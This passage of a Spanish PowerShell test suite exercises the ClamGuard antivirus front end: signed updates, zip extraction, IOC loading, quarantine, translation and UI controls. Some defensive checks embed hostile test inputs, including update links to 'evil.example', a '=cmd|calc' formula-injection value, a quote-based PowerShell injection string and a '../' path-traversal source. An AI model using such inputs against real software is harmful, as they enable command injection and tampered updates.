Add-Content -Path $relSums -Value (('0' * 64) + '  otro.txt') -Encoding ASCII
Set-Content -Path $relSums -Value ((Get-Content $relSums) -replace '^[0-9a-f]{64}(  ClamGuard\.exe)$', (('9' * 64) + '$1')) -Encoding ASCII
try { & $ps -NoProfile -ExecutionPolicy Bypass -File $signScript -Sums $relSums -Key $keyFile 2>&1 | Out-Null } catch { }
Check 'sign-release.ps1 no firma huellas que no coinciden' (-not (Test-Path ($relSums + '.sig')))
Remove-Item $keyFile -Force
$zipDir = Join-Path $work 'zip'; New-Item -ItemType Directory -Force -Path $zipDir | Out-Null
$exeSrc = Join-Path $zipDir 'ClamGuard.exe'; [IO.File]::WriteAllBytes($exeSrc, [byte[]](77, 90, 1, 2, 3))
$readmeSrc = Join-Path $zipDir 'README.md'; Set-Content $readmeSrc 'x'
$goodZip = Join-Path $work 'bueno.zip'; Compress-Archive -Path $exeSrc, $readmeSrc -DestinationPath $goodZip -Force
$out = Join-Path $work 'extraido.exe'; $zerr = ''
Check 'Se extrae solo ClamGuard.exe del paquete' (([ClamGuard.UpdateChecker]::ExtractExe($goodZip, $out, [ref]$zerr)) -and ((Get-Item $out).Length -eq 5)) $zerr
$noExeZip = Join-Path $work 'sinexe.zip'; Compress-Archive -Path $readmeSrc -DestinationPath $noExeZip -Force
Check 'Un paquete sin ClamGuard.exe se rechaza' (-not [ClamGuard.UpdateChecker]::ExtractExe($noExeZip, $out, [ref]$zerr))
Add-Type -AssemblyName System.IO.Compression
$slipZip = Join-Path $work 'slip.zip'
$fsz = [IO.File]::Open($slipZip, 'Create'); $za = New-Object IO.Compression.ZipArchive($fsz, [IO.Compression.ZipArchiveMode]::Create)
$en = $za.CreateEntry('sub/ClamGuard.exe'); $sw = $en.Open(); $sw.WriteByte(77); $sw.Dispose(); $za.Dispose(); $fsz.Dispose()
Check 'Una entrada en subcarpeta no se acepta' (-not [ClamGuard.UpdateChecker]::ExtractExe($slipZip, $out, [ref]$zerr))
$verr = ''
Check 'Un ejecutable de la misma version no se instala' (-not [ClamGuard.UpdateChecker]::ValidateStagedExe($Exe, [ClamGuard.AppPaths]::ProductVersion, [ref]$verr)) $verr
Check 'Una version que no coincide no se instala' (-not [ClamGuard.UpdateChecker]::ValidateStagedExe($Exe, '9.9.9', [ref]$verr))
Check 'Un archivo que no es ClamGuard no se instala' (-not [ClamGuard.UpdateChecker]::ValidateStagedExe($readmeSrc, '9.9.9', [ref]$verr))
$relJson = '{"tag_name":"v99.0.0","html_url":"https://github.com/' + [ClamGuard.UpdateChecker]::Repo + '/releases/tag/v99.0.0","draft":false,"prerelease":false,"assets":[' +
  '{"name":"ClamGuard-99.0.0-win.zip","browser_download_url":"https://github.com/' + [ClamGuard.UpdateChecker]::Repo + '/releases/download/v99.0.0/ClamGuard-99.0.0-win.zip","digest":"sha256:' + ('d' * 64) + '","size":10},' +
  '{"name":"SHA256SUMS.txt","browser_download_url":"https://github.com/' + [ClamGuard.UpdateChecker]::Repo + '/releases/download/v99.0.0/SHA256SUMS.txt","size":10},' +
  '{"name":"SHA256SUMS.txt.sig","browser_download_url":"https://github.com/' + [ClamGuard.UpdateChecker]::Repo + '/releases/download/v99.0.0/SHA256SUMS.txt.sig","size":10}]}'
$ri = [ClamGuard.UpdateChecker]::ParseRelease($relJson)
Check 'Version publicada con firma se reconoce' (($ri -ne $null) -and $ri.IsSigned -and $ri.CanVerify -and ($ri.Version -eq '99.0.0'))
$ri2 = [ClamGuard.UpdateChecker]::ParseRelease($relJson.Replace(',{"name":"SHA256SUMS.txt.sig"', ',{"name":"otro"').Replace('SHA256SUMS.txt.sig","size"', 'otro.txt","size"'))
Check 'Sin firma no se instala sola' (($ri2 -ne $null) -and (-not $ri2.IsSigned))
$ri3 = [ClamGuard.UpdateChecker]::ParseRelease($relJson.Replace('v99.0.0', 'v0.0.1'))
Check 'Una version anterior no se ofrece' ($null -eq $ri3)
$ri4 = [ClamGuard.UpdateChecker]::ParseRelease($relJson.Replace('https://github.com/' + [ClamGuard.UpdateChecker]::Repo, 'https://evil.example'))
Check 'Enlaces de otro sitio no se aceptan' (($ri4 -eq $null) -or ((-not $ri4.IsSigned) -and ([string]::IsNullOrEmpty($ri4.DownloadUrl))))

# --- Analisis programado --------------------------------------------------------
Section 'Analisis programado'
$s = New-Object ClamGuard.AppSettings
$s.ScheduledScanEnabled = $true; $s.ScheduledScanDay = 0; $s.ScheduledScanHour = 10
$none = [Nullable[datetime]]$null
Check 'Toca a la hora programada' ([ClamGuard.ScheduledScanLoop]::IsDue($s, [datetime]'2026-12-07 10:30', $none))
Check 'No toca antes de la hora' (-not [ClamGuard.ScheduledScanLoop]::IsDue($s, [datetime]'2026-12-07 09:59', $none))
Check 'No toca pasadas 6 horas' (-not [ClamGuard.ScheduledScanLoop]::IsDue($s, [datetime]'2026-12-07 16:30', $none))
$done = [Nullable[datetime]]([datetime]'2026-12-07 10:05').ToUniversalTime()
Check 'No se repite el mismo dia' (-not [ClamGuard.ScheduledScanLoop]::IsDue($s, [datetime]'2026-12-07 11:00', $done))
$s.ScheduledScanDay = 1
Check 'Lunes: toca un lunes' ([ClamGuard.ScheduledScanLoop]::IsDue($s, [datetime]'2026-12-07 10:30', $none))
Check 'Lunes: no toca un martes' (-not [ClamGuard.ScheduledScanLoop]::IsDue($s, [datetime]'2026-12-08 10:30', $none))
$s.ScheduledScanEnabled = $false
Check 'Desactivado: nunca toca' (-not [ClamGuard.ScheduledScanLoop]::IsDue($s, [datetime]'2026-12-07 10:30', $none))

# --- Historial ----------------------------------------------------------------------
Section 'Historial de amenazas'
[ClamGuard.ThreatHistory]::Add('C:\a;b\"x".exe', '=cmd|calc', 'cuarentena', ('ab' * 32))
$hist = [ClamGuard.ThreatHistory]::Load()
Check 'La ruta con ; y comillas se conserva' ($hist[0].Path -eq 'C:\a;b\"x".exe') $hist[0].Path
Check 'La firma se conserva' ($hist[0].Threat -eq '=cmd|calc')
$line = Get-Content (Join-Path $env:CLAMGUARD_DATA 'history\threats.csv') | Select-Object -Last 1
Check 'El CSV neutraliza formulas' ($line -match ";'=cmd") $line
$htmlOut = Join-Path $work 'informe.html'
[ClamGuard.ThreatHistory]::ExportHtml($hist, $htmlOut)
Check 'El HTML escapa el contenido' (-not ((Get-Content $htmlOut -Raw) -match '"x"\.exe<'))
Check 'Enlace de VirusTotal valido' ([ClamGuard.ThreatHistory]::VirusTotalUrl(('ab' * 32)) -like 'https://www.virustotal.com/gui/file/*')
Check 'Hash no valido sin enlace' ([ClamGuard.ThreatHistory]::VirusTotalUrl('zz') -eq $null)

# --- Instalacion en Archivos de programa ------------------------------------------
Section 'Instalacion en Archivos de programa'
Check 'Ruta de servicio con comillas' ([ClamGuard.Deployment]::ExeFromImagePath('"C:\Program Files\ClamGuard\ClamGuard.exe" --service') -eq 'C:\Program Files\ClamGuard\ClamGuard.exe')
Check 'Ruta de servicio sin comillas' ([ClamGuard.Deployment]::ExeFromImagePath('C:\Tools\ClamGuard.exe --service') -eq 'C:\Tools\ClamGuard.exe')
Check 'Comparacion de rutas sin distinguir mayusculas' ([ClamGuard.Deployment]::SamePath('C:\PROGRAM FILES\ClamGuard\', 'c:\program files\clamguard'))
Check 'La carpeta de instalacion esta en Archivos de programa' ([ClamGuard.Deployment]::InstallDir -like ($env:ProgramFiles + '*'))
Check 'La compilacion de prueba se reconoce' ([ClamGuard.Deployment]::IsTestBuild)
$dexe = $null; $derr2 = ''
Check 'La compilacion de prueba no se instala' (-not [ClamGuard.Deployment]::Deploy([ref]$dexe, [ref]$derr2))
Check 'Version actual coherente con el producto' ([ClamGuard.Deployment]::CurrentVersion().ToString() -eq ([ClamGuard.AppPaths]::ProductVersion + '.0'))
$fileVersion = [Diagnostics.FileVersionInfo]::GetVersionInfo($Exe).FileVersion
Check 'AssemblyFileVersion coincide con ProductVersion' ($fileVersion -eq ([ClamGuard.AppPaths]::ProductVersion + '.0')) $fileVersion

# --- Herramientas del sistema y PowerShell -------------------------------------
Section 'Herramientas del sistema y scripts'
$sysCmd = [ClamGuard.SystemTools]::Resolve('cmd.exe')
Check 'cmd.exe se resuelve a System32' ($sysCmd -eq (Join-Path $sys32 'cmd.exe')) $sysCmd
Check 'powershell.exe se resuelve a su ruta completa' ([ClamGuard.SystemTools]::Resolve('powershell.exe') -like '*\System32\WindowsPowerShell\v1.0\powershell.exe')
Check 'Una ruta completa no se modifica' ([ClamGuard.SystemTools]::Resolve('C:\x\y.exe') -eq 'C:\x\y.exe')
$threw = $false
try { [void][ClamGuard.SystemTools]::Resolve('no-existe-clamguard.exe') } catch { $threw = $true }
Check 'Una herramienta inexistente no se busca fuera de System32' $threw

$tricky = "a" + [char]0x2019 + "; Write-Output INYECTADO; " + [char]0x2018 + "b'c"
$lines = New-Object 'System.Collections.Generic.List[string]'
[void][ClamGuard.PsScript]::Run('$x = ' + [ClamGuard.PsScript]::Quote($tricky) + '; $x', $null, 60000, [Threading.CancellationToken]::None, $lines)
Check 'Las comillas tipograficas no permiten inyectar codigo' (($lines.Count -eq 1) -and ($lines[0] -eq $tricky)) ($lines -join ' | ')
$env2 = New-Object 'System.Collections.Generic.Dictionary[string,string]'
$expected = "ruta con 'comillas' y " + [char]0x00F1
$env2['CG_TEST_VALUE'] = $expected
$lines2 = New-Object 'System.Collections.Generic.List[string]'
[void][ClamGuard.PsScript]::Run('$env:CG_TEST_VALUE', $env2, 60000, [Threading.CancellationToken]::None, $lines2)
Check 'Los datos llegan por variable de entorno intactos' ($lines2.Count -ge 1 -and $lines2[0] -eq $expected) ($lines2 -join ' | ')

# --- IOCs -------------------------------------------------------------------------
Section 'Indicadores de compromiso (IOC)'
Check 'Tipo de hash STIX normalizado' ([ClamGuard.IocStore]::NormalizeType('file', "hashes.'SHA-256'") -eq 'file:hashes.sha256')
Check 'Tipo MD5 normalizado' ([ClamGuard.IocStore]::NormalizeType('file', "hashes.MD5") -eq 'file:hashes.md5')
Check 'Origen normal aceptado' ([ClamGuard.IocStore]::BuildSourceUrl('mvt-project', 'mvt-indicators', 'main', '2023-03-29_pegasus/pegasus.stix2') -ne $null)
Check 'Origen con .. rechazado' ([ClamGuard.IocStore]::BuildSourceUrl('a', 'b', 'main', '../../x.stix2') -eq $null)
Check 'Origen con caracteres raros rechazado' ([ClamGuard.IocStore]::BuildSourceUrl('a?x=1', 'b', 'main', 'x.stix2') -eq $null)
Check 'Origen que no es STIX rechazado' ([ClamGuard.IocStore]::BuildSourceUrl('a', 'b', 'main', 'x.exe') -eq $null)
$n1 = [ClamGuard.IocStore]::LocalFileName('https://raw.githubusercontent.com/a/r1/main/indicators.stix2')
$n2 = [ClamGuard.IocStore]::LocalFileName('https://raw.githubusercontent.com/b/r2/main/indicators.stix2')
Check 'Dos origenes con el mismo nombre no se pisan' ($n1 -ne $n2) "$n1 / $n2"
Check 'Contenido STIX reconocido' ([ClamGuard.IocStore]::LooksLikeStix('{"type":"bundle","objects":[]}'))
Check 'Pagina HTML rechazada como IOC' (-not [ClamGuard.IocStore]::LooksLikeStix('<html><body>404</body></html>'))
Check 'Un indicador corto no coincide como subcadena' (-not [ClamGuard.IocStore]::Matches('file:path', 'a', 'C:\Users\ana\file.txt'))
Check 'Un indicador de ruta largo coincide' ([ClamGuard.IocStore]::Matches('file:path', '\AppData\Roaming\evilapp', 'C:\Users\x\AppData\Roaming\evilapp\run.exe'))
Check 'Nombre de archivo: solo igualdad exacta' (-not [ClamGuard.IocStore]::Matches('file:name', 'evil.exe', 'notevil.exe'))
Check 'Nombre de archivo exacto coincide' ([ClamGuard.IocStore]::Matches('file:name', 'Evil.exe', 'evil.EXE'))
Check 'Nombre de archivo dentro de una orden del registro' ([ClamGuard.IocStore]::ContainsFileName('"C:\x\evil.exe" /run', 'evil.exe'))
Check 'Nombre parecido dentro de una orden no coincide' (-not [ClamGuard.IocStore]::ContainsFileName('C:\x\notevil.exe', 'evil.exe'))

$iocDir = [ClamGuard.IocStore]::IocDir
New-Item -ItemType Directory -Force $iocDir | Out-Null
$target = Join-Path $work 'iocscan'
New-Item -ItemType Directory $target | Out-Null
$suspect = Join-Path $target 'sospechoso.bin'
Set-Content $suspect 'muestra para IOC'
$sha = (Get-FileHash $suspect -Algorithm SHA256).Hash.ToLowerInvariant()
$stix = '{"type":"bundle","objects":[{"type":"indicator","pattern":"[file:hashes.' + "'SHA-256'" + ' = ' + "'" + $sha + "'" + ']"},{"type":"indicator","pattern":"[domain-name:value = ' + "'malo.example'" + ']"}]}'
[IO.File]::WriteAllText((Join-Path $iocDir 'prueba__local__test.stix2'), $stix)
[ClamGuard.IocStore]::InvalidateCache()
$all = [ClamGuard.IocStore]::LoadAll()
Check 'Los IOCs de prueba se cargan' ($all.Count -eq 2) ("cargados: " + $all.Count)
Check 'El hash se guarda con el tipo normalizado' (@($all | Where-Object { $_.Type -eq 'file:hashes.sha256' }).Count -eq 1)
$found = [ClamGuard.IocStore]::Search($null, [Threading.CancellationToken]::None, $null, [string[]]@($target))
Check 'La busqueda encuentra el archivo por su SHA-256' (@($found | Where-Object { $_.Location -eq $suspect }).Count -eq 1) ("coincidencias: " + $found.Count)
[IO.File]::WriteAllText((Join-Path $iocDir 'roto.json'), ('{"pattern":"[' + ('a' * 5000) + ']"}'))
[ClamGuard.IocStore]::InvalidateCache()
Check 'Un archivo de IOCs malformado no rompe la carga' ([ClamGuard.IocStore]::LoadAll().Count -eq 2)

# --- Traduccion --------------------------------------------------------------------
Section 'Traduccion al ingles'
[ClamGuard.L10n]::Load('es-ES')
$sample = 'Detener el an' + [char]0x00E1 + 'lisis'
Check 'En espanol los textos no cambian' ([ClamGuard.L10n]::Tr($sample) -eq $sample)
Check 'En espanol las claves de menu funcionan' ([ClamGuard.L10n]::T('menu.about') -eq 'Acerca de')

[ClamGuard.L10n]::Load('en')
Check 'Idioma ingles cargado' ([ClamGuard.L10n]::Language -eq 'en')
Check 'Clave de menu traducida' ([ClamGuard.L10n]::T('menu.about') -eq 'About')
$enPath = Join-Path $root 'lang\en.json'
$enJson = [IO.File]::ReadAllText($enPath, [Text.Encoding]::UTF8)
Add-Type -AssemblyName System.Web.Extensions
$serializer = New-Object System.Web.Script.Serialization.JavaScriptSerializer
$serializer.MaxJsonLength = 16MB
$dict = $serializer.Deserialize($enJson, [System.Collections.Generic.Dictionary[string,string]])
Check 'lang\en.json es JSON valido y tiene entradas' ($dict.Count -gt 700) ("entradas: " + $dict.Count)
$wrong = @()
$badPlaceholders = @()
foreach ($pair in $dict.GetEnumerator()) {
    if ([ClamGuard.L10n]::Tr($pair.Key) -cne $pair.Value) { $wrong += $pair.Key }
    $a = @([regex]::Matches($pair.Key, '\{\d+[^}]*\}') | ForEach-Object { $_.Value } | Sort-Object)
    $b = @([regex]::Matches($pair.Value, '\{\d+[^}]*\}') | ForEach-Object { $_.Value } | Sort-Object)
    if (($a -join '|') -ne ($b -join '|')) { $badPlaceholders += $pair.Key }
}
Check 'Todas las entradas se traducen exactamente' ($wrong.Count -eq 0) ("fallan: " + ($wrong | Select-Object -First 3) -join ' / ')
Check 'Los marcadores {0} se conservan en todas las traducciones' ($badPlaceholders.Count -eq 0) (($badPlaceholders | Select-Object -First 3) -join ' / ')
$prefix = $dict['No se pudo eliminar ']
Check 'Frase compuesta: se traduce la parte conocida' ([ClamGuard.L10n]::Tr('No se pudo eliminar C:\x\malo.exe') -eq ($prefix + 'C:\x\malo.exe'))
Check 'No se traducen trozos dentro de una palabra' ([ClamGuard.L10n]::Tr('Detenerlo') -eq 'Detenerlo')
Check 'Las rutas y datos no se alteran' ([ClamGuard.L10n]::Tr('C:\Users\ana\Cuarentena\x.exe') -eq 'C:\Users\ana\Cuarentena\x.exe')
Check 'Plantilla con orden distinto en ingles' ([ClamGuard.L10n]::T('hace {0} min', 5) -eq '5 min ago')
[ClamGuard.L10n]::Load('es-ES')

# --- Iconos de las tarjetas ------------------------------------------------------
Section 'Iconos centrados en su recuadro'
Add-Type -AssemblyName System.Windows.Forms, System.Drawing
function Get-InkBox([string]$glyph, [int]$size) {
    $badge = New-Object ClamGuard.IconBadge
    $badge.Size = New-Object System.Drawing.Size $size, $size
    $badge.BackColor = [System.Drawing.Color]::White
    $badge.BadgeColor = [System.Drawing.Color]::White
    $badge.GlyphColor = [System.Drawing.Color]::Black
    $badge.Glyph = $glyph
    $bmp = New-Object System.Drawing.Bitmap $size, $size
    $badge.DrawToBitmap($bmp, (New-Object System.Drawing.Rectangle 0, 0, $size, $size))
    $minX = $size; $minY = $size; $maxX = -1; $maxY = -1
    for ($y = 0; $y -lt $size; $y++) { for ($x = 0; $x -lt $size; $x++) {
        if ($bmp.GetPixel($x, $y).R -lt 160) {
            if ($x -lt $minX) { $minX = $x }; if ($x -gt $maxX) { $maxX = $x }
            if ($y -lt $minY) { $minY = $y }; if ($y -gt $maxY) { $maxY = $y }
        } } }
    $bmp.Dispose(); $badge.Dispose()
    return @{ MinX = $minX; MinY = $minY; MaxX = $maxX; MaxY = $maxY }
}
$glyphs = [ordered]@{ 'escudo' = [ClamGuard.Theme]::GlyphShield; 'lupa' = [ClamGuard.Theme]::GlyphScan;
                      'actualizar' = [ClamGuard.Theme]::GlyphRefresh; 'informacion' = [ClamGuard.Theme]::GlyphInfo }
foreach ($size in 42, 52) {
    foreach ($name in $glyphs.Keys) {
        $box = Get-InkBox $glyphs[$name] $size
        $drawn = $box.MaxX -ge 0
        $margin = [Math]::Min([Math]::Min($box.MinX, $box.MinY), [Math]::Min($size - 1 - $box.MaxX, $size - 1 - $box.MaxY))
        $cx = ($box.MinX + $box.MaxX) / 2.0; $cy = ($box.MinY + $box.MaxY) / 2.0
        $mid = ($size - 1) / 2.0
        $detail = "caja=($($box.MinX),$($box.MinY))-($($box.MaxX),$($box.MaxY)) en ${size}px"
        Check "Icono $name dibujado y con margen en ${size}px" ($drawn -and $margin -ge [Math]::Floor($size * 0.2)) $detail
        Check "Icono $name centrado en ${size}px" ($drawn -and [Math]::Abs($cx - $mid) -le 1.5 -and [Math]::Abs($cy - $mid) -le 1.5) $detail
    }
}

# --- Valores por defecto y politica ante amenazas ---------------------------------
Section 'Valores por defecto y politica ante amenazas'
$def = New-Object ClamGuard.AppSettings
Check 'Proteccion en tiempo real activada por defecto' $def.OnAccessEnabled
Check 'Analisis de USB activado por defecto' $def.ScanRemovableDrives
Check 'Motor con pocos privilegios por defecto' $def.ClamdLowPrivilege
Check 'Vigilar todos los usuarios por defecto' $def.MonitorAllProfiles
Check 'Dos hilos de analisis por defecto' ($def.ScanThreads -eq 2)
Check 'Deteccion heuristica reconocida' ([ClamGuard.ThreatActions]::IsHeuristic('Heuristics.Encrypted.PDF'))
Check 'Deteccion PUA reconocida' ([ClamGuard.ThreatActions]::IsHeuristic('PUA.Win.Tool.Agent'))
Check 'Firma normal no es heuristica' (-not [ClamGuard.ThreatActions]::IsHeuristic('Win.Trojan.Agent-123'))
Check 'Limite superado reconocido' ([ClamGuard.FileMonitor]::IsLimitsExceeded('Heuristics.Limits.Exceeded.MaxFileSize'))
$profiles = [ClamGuard.AppPaths]::UserProfileDirectories()
Check 'Se encuentran los perfiles de usuario del equipo' ($profiles.Count -ge 1) ("perfiles: " + $profiles.Count)
$def.MonitorPaths = New-Object 'System.Collections.Generic.List[string]'
$eff = [ClamGuard.AppPaths]::EffectiveMonitorPaths($def)
Check 'Con todos los usuarios se vigilan sus carpetas' (@($eff | Where-Object { $_ -like '*\Desktop' -or $_ -like '*\Downloads' }).Count -ge 1) ($eff -join ' | ')

# --- Resultados del analizador -----------------------------------------------------------
Section 'Resultados del analizador'
$scannerType = $asm.GetType('ClamGuard.Scanner')
$stateType = $scannerType.GetNestedType('ScanState', [Reflection.BindingFlags]'NonPublic')
$sr = New-Object ClamGuard.ScanResult
$state = $stateType.GetConstructors()[0].Invoke([object[]]@($sr.psobject.BaseObject, $null, $null, 'clamd', [long]10))
$stateType.GetMethod('HandleLine').Invoke($state, [object[]]@('C:\dir con: dos puntos\malo.exe: Win.Test.EICAR_HDB-1 FOUND', $false)) | Out-Null
$stateType.GetMethod('HandleLine').Invoke($state, [object[]]@('C:\limpio.txt: OK', $false)) | Out-Null
Check 'Se interpreta la linea FOUND (ruta con dos puntos)' ($sr.Threats.Count -eq 1 -and $sr.Threats[0].Path -eq 'C:\dir con: dos puntos\malo.exe') ($sr.Threats[0].Path)
Check 'Se interpreta el nombre de la firma' ($sr.Threats[0].Signature -eq 'Win.Test.EICAR_HDB-1') ($sr.Threats[0].Signature)

$allowFile = Join-Path $work 'permitido.bin'
Set-Content $allowFile 'falso positivo'
$allowHash = (Get-FileHash $allowFile -Algorithm SHA256).Hash.ToLowerInvariant()
$h0 = ''
Check 'Un archivo no permitido no se ignora' (-not [ClamGuard.AllowList]::IsAllowed($allowFile, [ref]$h0))
[ClamGuard.AllowList]::Add($allowHash, 'prueba')
Check 'Un archivo marcado como seguro se reconoce' ([ClamGuard.AllowList]::IsAllowed($allowFile, [ref]$h0))
$fr = New-Object ClamGuard.ScanResult
foreach ($pair in @(@($allowFile, 'Win.Test.A'), @('C:\x\grande.zip', 'Heuristics.Limits.Exceeded.MaxScanSize'), @('C:\x\malo.exe', 'Win.Test.B'))) {
    $t = New-Object ClamGuard.ScanThreat; $t.Path = $pair[0]; $t.Signature = $pair[1]; $fr.Threats.Add($t)
}
[ClamGuard.Scanner]::FilterThreats($fr, $null)
Check 'Se descartan los permitidos y los limites superados' ($fr.Threats.Count -eq 1 -and $fr.Threats[0].Path -eq 'C:\x\malo.exe')
[ClamGuard.AllowList]::Remove($allowHash)
Check 'Quitar de la lista de seguros funciona' (-not [ClamGuard.AllowList]::IsAllowed($allowFile, [ref]$h0))

# --- Candados, auditoria y canal ---------------------------------------------------------
Section 'Candados, auditoria y argumentos'
$lockA = [ClamGuard.DataLock]::Acquire('prueba', [TimeSpan]::FromSeconds(1))
$lockB = [ClamGuard.DataLock]::Acquire('prueba', [TimeSpan]::FromMilliseconds(300))
Check 'El candado en archivo es exclusivo' ($lockA -ne $null -and $lockB -eq $null)
$lockA.Dispose()
$lockC = [ClamGuard.DataLock]::Acquire('prueba', [TimeSpan]::FromSeconds(1))
Check 'El candado se libera al cerrarlo' ($lockC -ne $null)
$lockC.Dispose()
$evt = "2026-12-07T10:00:00.0000000Z`tana`tEQUIPO`tC:\datos\informe.docx`t0x10000`tC:\Windows\explorer.exe"
$readable = [ClamGuard.Audit]::ToReadable($evt)
Check 'Evento de auditoria legible (usuario, accion y objeto)' ($readable -like '*EQUIPO\ana elimin* C:\datos\informe.docx (proceso: C:\Windows\explorer.exe)') $readable
Check 'Mascara de escritura reconocida' ([ClamGuard.Audit]::DescribeMask([ClamGuard.Audit]::ParseMask('0x2')) -like 'cre*')
Check 'Mascara de lectura reconocida' ([ClamGuard.Audit]::DescribeMask(1) -like '*lectura*')
$programType = $asm.GetType('ClamGuard.Program')
$normalize = $programType.GetMethod('NormalizeScanArgument', [Reflection.BindingFlags]'NonPublic,Static')
Check 'Analizar una unidad completa desde el Explorador' ($normalize.Invoke($null, [object[]]@('C:"')) -eq 'C:\')
Check 'Una ruta normal no cambia' ($normalize.Invoke($null, [object[]]@('C:\x\y.exe')) -eq 'C:\x\y.exe')
Check 'Sin instalar, no hay ejecutable preferido para registrar' ([ClamGuard.Deployment]::PreferredExe -eq $null -or (Test-Path ([ClamGuard.Deployment]::InstalledExe)))

# --- Firma digital ----------------------------------------------------------------------
Section 'Firma digital (Authenticode)'
$signed = Join-Path $env:ProgramFiles 'Windows Defender\MpCmdRun.exe'
if (Test-Path $signed) {
    $m = ''
    Check 'Un archivo firmado por el editor esperado se acepta' ([ClamGuard.Authenticode]::CheckOptionalPublisher($signed, 'Microsoft', [ref]$m)) $m
    Check 'Un archivo firmado por otro editor se rechaza' (-not [ClamGuard.Authenticode]::CheckOptionalPublisher($signed, 'Cisco', [ref]$m)) $m
}
$m = ''
Check 'Un archivo sin firma se acepta (vale el SHA-256)' ([ClamGuard.Authenticode]::CheckOptionalPublisher($Exe, 'Cisco', [ref]$m)) $m

# --- Cuarentena v2 y restauracion bloqueada ---------------------------------------------
Section 'Cuarentena v2'
$qdir = Join-Path $work 'qv2'
New-Item -ItemType Directory $qdir | Out-Null
$qfile = Join-Path $qdir 'repetido.exe'
Set-Content $qfile 'contenido repetido'
$q1 = [ClamGuard.QuarantineStore]::QuarantineFile($qfile, 'Test.Dup')
$payload = Join-Path $env:CLAMGUARD_DATA ('quarantine\' + $q1.Entry.Id + '.qtn')
$magic = [Text.Encoding]::ASCII.GetString([IO.File]::ReadAllBytes($payload), 0, 4)
Check 'Formato de cuarentena v2' ($magic -eq 'CGQ2') $magic
Set-Content $qfile 'contenido repetido'
$q2 = [ClamGuard.QuarantineStore]::QuarantineFile($qfile, 'Test.Dup')
Check 'El mismo archivo no se duplica en la cuarentena' ($q2.Entry.Id -eq $q1.Entry.Id)
$rerr = ''
Check 'Restaurar con la cadena de carpetas bloqueada' ([ClamGuard.QuarantineStore]::Restore($q1.Entry, $false, [ref]$rerr)) $rerr
$chainErr = ''
$chain = [ClamGuard.SecureFs]::LockDirectoryChain($qdir, [ref]$chainErr)
Check 'Se bloquea la cadena de una carpeta normal' ($null -ne $chain) $chainErr
[ClamGuard.SecureFs]::ReleaseAll($chain)
$chain2 = [ClamGuard.SecureFs]::LockDirectoryChain($link, [ref]$chainErr)
Check 'No se bloquea (ni se usa) una cadena con una union' ($null -eq $chain2)
$st2 = New-Object ClamGuard.AppState
$st2.EngineStatus = 'puerto-ocupado'; $st2.EngineDetail = 'PID 1'
Check 'Estado del motor descrito para la interfaz' ([ClamGuard.EngineHealth]::Describe($st2) -like '*puerto*')
$st2.EngineStatus = 'ok'
Check 'Motor correcto sin aviso' ([ClamGuard.EngineHealth]::Describe($st2) -eq $null)

Section 'Interfaz: controles'
$t = New-Object ClamGuard.ToggleSwitch
$changed = 0; $t.add_CheckedChanged({ $script:changed++ })
Check 'Interruptor empieza apagado' (-not $t.Checked)
$t.Toggle()
Check 'Interruptor se enciende y avisa' ($t.Checked -and $script:changed -eq 1)
$t.Enabled = $false; $t.Toggle()
Check 'Interruptor deshabilitado no cambia' ($t.Checked -and $script:changed -eq 1)
$row = New-Object ClamGuard.SettingRow 'Titulo', 'Descripcion larga que debe partirse en varias lineas sin meterse debajo del control', (New-Object ClamGuard.ToggleSwitch)
$row.Width = 500; $row.PerformLayout()
Check 'Fila: el texto no invade el control' ($row.DescriptionLabel.Right -le $row.Editor.Left) "$($row.DescriptionLabel.Right) > $($row.Editor.Left)"
Check 'Fila: el control queda dentro' ($row.Editor.Right -le $row.Width)
$card = New-Object ClamGuard.SectionCard 'Seccion', 'Texto'
$card.Width = 600; $card.AddRow($row); $card.PerformLayout()
$longText = 'Descripcion muy larga. ' * 12
$row.DescriptionLabel.Text = $longText; $row.PerformLayout()
$row2 = New-Object ClamGuard.SettingRow 'Titulo', 'Corta', (New-Object ClamGuard.ToggleSwitch)
$row2.Width = 500; $row2.PerformLayout()
Check 'Fila: la descripcion larga se parte y la fila crece' ($row.Height -gt $row2.Height) "$($row.Height) <= $($row2.Height)"
$card.AddRow($row2); $card.PerformLayout()
$rowsTotal = $row.Height + $row2.Height
Check 'Tarjeta crece con sus filas' ($card.Height -ge ($card.Padding.Top + $rowsTotal)) "$($card.Height) < $($card.Padding.Top) + $rowsTotal"
$host700 = New-Object System.Windows.Forms.Panel
$host700.Width = 700; $host700.Padding = New-Object System.Windows.Forms.Padding 10
$card2 = New-Object ClamGuard.SectionCard 'Seccion', 'Texto'
$host700.Controls.Add($card2); $host700.PerformLayout()
Check 'Tarjeta ocupa el ancho del contenedor' ($card2.Width -eq ($host700.ClientSize.Width - 20)) "$($card2.Width) vs $($host700.ClientSize.Width)"
$onClick = [System.Windows.Forms.Control].GetMethod('OnClick', [Reflection.BindingFlags]'NonPublic,Instance')
$tRow = New-Object ClamGuard.SettingRow 'Titulo', 'Descripcion', (New-Object ClamGuard.ToggleSwitch)
$onClick.Invoke($tRow.TitleLabel, @([EventArgs]::Empty))
$afterTitle = $tRow.Editor.Checked
$onClick.Invoke($tRow.DescriptionLabel, @([EventArgs]::Empty))
Check 'Fila: pulsar el titulo o la descripcion cambia el interruptor' ($afterTitle -and -not $tRow.Editor.Checked)
$tRow.Editor.Enabled = $false
$onClick.Invoke($tRow.TitleLabel, @([EventArgs]::Empty))
Check 'Fila: pulsar el texto no cambia un interruptor deshabilitado' (-not $tRow.Editor.Checked)
$bRow = New-Object ClamGuard.SettingRow 'Titulo', 'Descripcion', (New-Object System.Windows.Forms.Button)
$onClick.Invoke($bRow.TitleLabel, @([EventArgs]::Empty))
Check 'Fila: pulsar el texto sin interruptor no falla' ($true)

Section 'Interfaz: menu lateral'
$nav = New-Object ClamGuard.NavSidebar
$null = $nav.AddItem('panel', [ClamGuard.Theme]::GlyphShield, 'Panel', $true)
$null = $nav.AddItem('firewall', [ClamGuard.Theme]::GlyphLock, 'Cortafuegos', $false)
$nav.AddSeparator()
$null = $nav.AddItem('settings', [ClamGuard.Theme]::GlyphSettings, 'Ajustes', $true)
$clicks = New-Object System.Collections.ArrayList
$nav.add_ItemClicked({ param($s, $e) [void]$clicks.Add("$($e.Key):$($e.IsPage)") })
$nav.Select('panel')
$nav.PerformClick('settings')
Check 'Clic avisa con la clave' ($clicks -contains 'settings:True')
Check 'Clic no cambia la seleccion por si solo' ($nav.SelectedKey -eq 'panel')
$nav.Select('settings')
Check 'Select cambia la seleccion' ($nav.SelectedKey -eq 'settings')
$nav.Select('firewall')
Check 'Una entrada de ventana no se selecciona' ($nav.SelectedKey -eq 'settings')

Section 'Interfaz: paginas'
